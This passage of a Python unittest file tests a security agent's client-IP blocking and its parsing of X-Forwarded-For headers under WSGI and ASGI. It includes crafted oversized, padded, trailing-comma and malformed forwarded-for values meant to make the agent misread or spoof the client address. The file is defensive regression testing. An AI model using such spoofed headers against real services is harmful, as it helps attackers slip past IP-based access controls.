                    "initial_policy_json": compat_policy,
                }
            ) as agent_trusted:
                if transport == "wsgi":
                    st_blk, body_blk, ctx_blk = _run_wsgi(
                        agent_trusted,
                        remote_addr="::ffff:10.0.0.5",
                        headers=padded_headers,
                    )
                    self.assertTrue(st_blk.startswith("403 "))
                else:
                    st_blk_i, body_blk, ctx_blk = asyncio.run(
                        _run_asgi(
                            agent_trusted,
                            client_ip="::ffff:10.0.0.5",
                            headers=padded_headers,
                        )
                    )
                    self.assertEqual(st_blk_i, 403)

                self.assertIsNone(ctx_blk, "blocked request must short-circuit before app")
                payload = json.loads(body_blk.decode("utf-8"))
                self.assertEqual(payload["rule_id"], "appsec.client_ip_blocked")
                self.assertEqual(payload["status"], 403)

                events = agent_trusted.pop_events()
                self.assertEqual(len(events), 1)
                ev = events[0]
                self.assertEqual(ev["class_uid"], 6003)
                self.assertIs(ev["blocked"], True)
                self.assertEqual(ev["xdr_rasp"]["rule_id"], "appsec.client_ip_blocked")
                self.assertEqual(ev["xdr_rasp"]["ioa_id"], "IOA-APP-IPBLOCK-001")
                self.assertEqual(ev["xdr_rasp"]["sink_category"], "client_ip_blocklist")
                self.assertEqual(ev["http_request"]["client_ip"], "198.51.100.7")
                self.assertNotIn("degradeReason", agent_trusted.health())

                # Oversized >4 KiB XFF header (left-truncated on comma boundary) also blocks!
                huge_headers = [(f"X-Dummy-{i:02d}", "p") for i in range(65)] + [
                    ("X-Forwarded-For", ("203.0.113.1, " * 400) + "198.51.100.8, 10.0.0.1")
                ]
                if transport == "wsgi":
                    st_huge, _, _ = _run_wsgi(
                        agent_trusted,
                        remote_addr="10.0.0.5",
                        headers=huge_headers,
                    )
                    self.assertTrue(st_huge.startswith("403 "))
                else:
                    # Also test 20 separate XFF headers in ASGI (rightmost 16 retained).
                    multi_xff = [
                        ("X-Forwarded-For", "203.0.113.1") for _ in range(19)
                    ] + [("X-Forwarded-For", "198.51.100.8, 10.0.0.1")]
                    st_multi, _, _ = asyncio.run(
                        _run_asgi(
                            agent_trusted,
                            client_ip="10.0.0.5",
                            headers=multi_xff,
                        )
                    )
                    self.assertEqual(st_multi, 403)

        # 3. `observe_only` allows and emits `would_block` (`blocked = false`, `sink_category = "client_ip_blocklist"`).
        for transport in ("wsgi", "asgi"):
            with RaspAgent(
                {
                    "service_name": f"py-ipblock-obs-{transport}",
                    "trusted_proxies": "192.0.2.0/24,10.0.0.0/8",
                    "allow_unsigned_local_policy": True,
                    "initial_policy_json": obs_policy,
                }
            ) as agent_obs:
                if transport == "wsgi":
                    st_obs, _, ctx_obs = _run_wsgi(
                        agent_obs,
                        remote_addr="10.0.0.5",
                        headers=padded_headers,
                    )
                    self.assertTrue(st_obs.startswith("200 "))
                else:
                    st_obs_i, _, ctx_obs = asyncio.run(
                        _run_asgi(
                            agent_obs,
                            client_ip="10.0.0.5",
                            headers=padded_headers,
                        )
                    )
                    self.assertEqual(st_obs_i, 200)

                self.assertIsNotNone(ctx_obs)
                obs_events = agent_obs.pop_events()
                self.assertEqual(len(obs_events), 1)
                obs_ev = obs_events[0]
                self.assertEqual(obs_ev["class_uid"], 6003)
                self.assertIs(obs_ev["blocked"], False)
                self.assertEqual(obs_ev["xdr_rasp"]["enforcement_action"], "would_block")
                self.assertEqual(obs_ev["xdr_rasp"]["rule_id"], "appsec.client_ip_blocked")
                self.assertEqual(obs_ev["xdr_rasp"]["sink_category"], "client_ip_blocklist")
                self.assertEqual(obs_ev["http_request"]["client_ip"], "198.51.100.7")

        # 4. R1-LOW-01: `RaspAgent.__init__` passes `XDR_TRUSTED_PROXIES` and `XDR_GROUP` from env
        #    and fails closed on invalid `XDR_GROUP` without mutating caller's labels dict.
        caller_labels = {"env": "prod"}
        with mock.patch.dict(
            os.environ,
            {
                "XDR_TRUSTED_PROXIES": "192.0.2.0/24,10.0.0.0/8",
                "XDR_GROUP": "dmz-web",
            },
        ):
            with RaspAgent(
                {
                    "service_name": "py-env-passthrough",
                    "labels": caller_labels,
                    "allow_unsigned_local_policy": True,
                    "initial_policy_json": compat_policy,
                }
            ) as env_agent:
                self.assertEqual(caller_labels, {"env": "prod"})
                st_env, _, _ = _run_wsgi(
                    env_agent,
                    remote_addr="10.0.0.5",
                    headers=padded_headers,
                )
                self.assertTrue(st_env.startswith("403 "))

            # Existing case-insensitive "GROUP" in labels is preserved without duplicate-key conflict.
            with RaspAgent(
                {
                    "service_name": "py-env-ci-group",
                    "labels": {"GROUP": "custom-group"},
                }
            ) as ci_agent:
                self.assertEqual(ci_agent.health()["healthState"], "active")

        with mock.patch.dict(os.environ, {"XDR_GROUP": "bad*\n"}):
            with self.assertRaises(RaspError):
                RaspAgent({"service_name": "py-env-bad-group"})

    def test_20_fail_closed_xff_left_truncation_sentinel_and_multi_header_drop(self) -> None:
        """Regression tests for R2B-HIGH-02 & R2B-MED-01:
        - Older XFF header that cannot fit a comma-delimited suffix in remaining bytes
          MUST be dropped cleanly (never mid-IP sliced).
        - Trailing-space + trailing-comma and malformed-prefix oversized single XFF headers
          MUST fail closed to Untrusted (triggering untrusted_xff_proxy_unconfigured when
          trusted_proxies is unset, never collapsing to DirectSocket or fabricating a
          TrustedProxy IP).
        """
        from xdr_rasp.context.scope import (
            XFF_TRUNCATED_SENTINEL,
            retain_request_headers,
        )

        # 1. R2B-HIGH-02: newer header consumes 4086 bytes (remaining = 10);
        #    older header "1.2.3.4, 198.51.100.7" MUST be dropped cleanly (NEVER "8.51.100.7").
        newer_4086 = "10.0.0.1," + (" " * 4069) + "10.0.0.1"
        self.assertEqual(len(newer_4086.encode("utf-8")), 4086)
        retained_multi = retain_request_headers(
            [
                ("X-Forwarded-For", "1.2.3.4, 198.51.100.7"),
                ("X-Forwarded-For", newer_4086),
            ]
        )
        retained_multi_vals = [v for k, v in retained_multi if k.lower() == "x-forwarded-for"]
        self.assertEqual(retained_multi_vals, [newer_4086])
        self.assertFalse(any("8.51.100.7" in v for v in retained_multi_vals))

        # 2. R2B-MED-01: unit checks on trailing-space/trailing-comma and malformed-prefix XFF.
        trailing_comma_spaces = "198.51.100.7," + (" " * 4096)
        retained_tc = [
            v
            for k, v in retain_request_headers([("X-Forwarded-For", trailing_comma_spaces)])
            if k.lower() == "x-forwarded-for"
        ]
        self.assertEqual(retained_tc, ["198.51.100.7,"])

        oversized_trailing_comma = ("198.18.0.1, " * 500) + "198.51.100.7," + (" " * 4096)
        retained_otc = [
            v
            for k, v in retain_request_headers([("X-Forwarded-For", oversized_trailing_comma)])
            if k.lower() == "x-forwarded-for"
        ]
        self.assertEqual(retained_otc, [XFF_TRUNCATED_SENTINEL])

        malformed_prefix = "garbage" + (" " * 4085) + "203.0.113.1"
        retained_mp = [
            v
            for k, v in retain_request_headers([("X-Forwarded-For", malformed_prefix)])
            if k.lower() == "x-forwarded-for"
        ]
        self.assertEqual(retained_mp, [XFF_TRUNCATED_SENTINEL])

        # 3. End-to-end TrustedProxyExtractor fail-closed assertions across all adversarial payloads.
        # Block all three CIDRs so collapsing to DirectSocket (10.0.0.5), stripping trailing comma
        # (198.51.100.7), or fabricating 203.0.113.1 would immediately fail the test with 403!
        all_blocked_policy = json.dumps(
            {
                "version": 1,
                "mode": "compatible",
                "sinks": {"virtual_patches": False},
                "blocked_client_cidrs": [
                    "10.0.0.0/8",
                    "198.51.100.0/24",
                    "203.0.113.0/24",
                ],
            }
        )
        for label, bad_xff in (
            ("trailing_comma_spaces", trailing_comma_spaces),
            ("oversized_trailing_comma", oversized_trailing_comma),
            ("malformed_prefix_ip", malformed_prefix),
        ):
            # (a) Unconfigured trusted_proxies on private peer 10.0.0.5:
            #     MUST stay Untrusted (ALLOW) AND set degradeReason = untrusted_xff_proxy_unconfigured.
            with RaspAgent(
                {
                    "service_name": f"py-r2b-noproxy-{label}",
                    "allow_unsigned_local_policy": True,
                    "initial_policy_json": all_blocked_policy,
                }
            ) as agent_unconf:
                v_unconf = agent_unconf.check_entry(
                    RequestContext(
                        request_id=f"req-unconf-{label}",
                        peer_ip="10.0.0.5",
                        method="GET",
                        path="/api/orders",
                        route="/api/orders",
                        headers=[("X-Forwarded-For", bad_xff)],
                    ),
                    raise_on_block=False,
                )
                self.assertEqual(
                    v_unconf.action,
                    VerdictAction.ALLOW,
                    f"{label} without trusted_proxies must fail closed to Untrusted (ALLOW)",
                )
                health = agent_unconf.health()
                self.assertEqual(health["healthState"], "degraded", f"{label}: {health}")
                self.assertEqual(
                    health.get("degradeReason"),
                    "untrusted_xff_proxy_unconfigured",
                    f"{label}: {health}",
                )

            # (b) Configured trusted_proxies = 10.0.0.0/8 on trusted peer 10.0.0.5:
            #     MUST fail closed to Untrusted (ALLOW), never DirectSocket or fabricated TrustedProxy!
            with RaspAgent(
                {
                    "service_name": f"py-r2b-trusted-{label}",
                    "trusted_proxies": "10.0.0.0/8",
                    "allow_unsigned_local_policy": True,
                    "initial_policy_json": all_blocked_policy,
                }
            ) as agent_trusted:
                v_trusted = agent_trusted.check_entry(
                    RequestContext(
                        request_id=f"req-trusted-{label}",
                        peer_ip="10.0.0.5",
                        method="GET",
                        path="/api/orders",
                        route="/api/orders",
                        headers=[("X-Forwarded-For", bad_xff)],
                    ),
                    raise_on_block=False,
                )
                self.assertEqual(
                    v_trusted.action,
                    VerdictAction.ALLOW,
                    f"{label} with trusted_proxies must fail closed to Untrusted (ALLOW)",
                )


if __name__ == "__main__":
    unittest.main(verbosity=2)
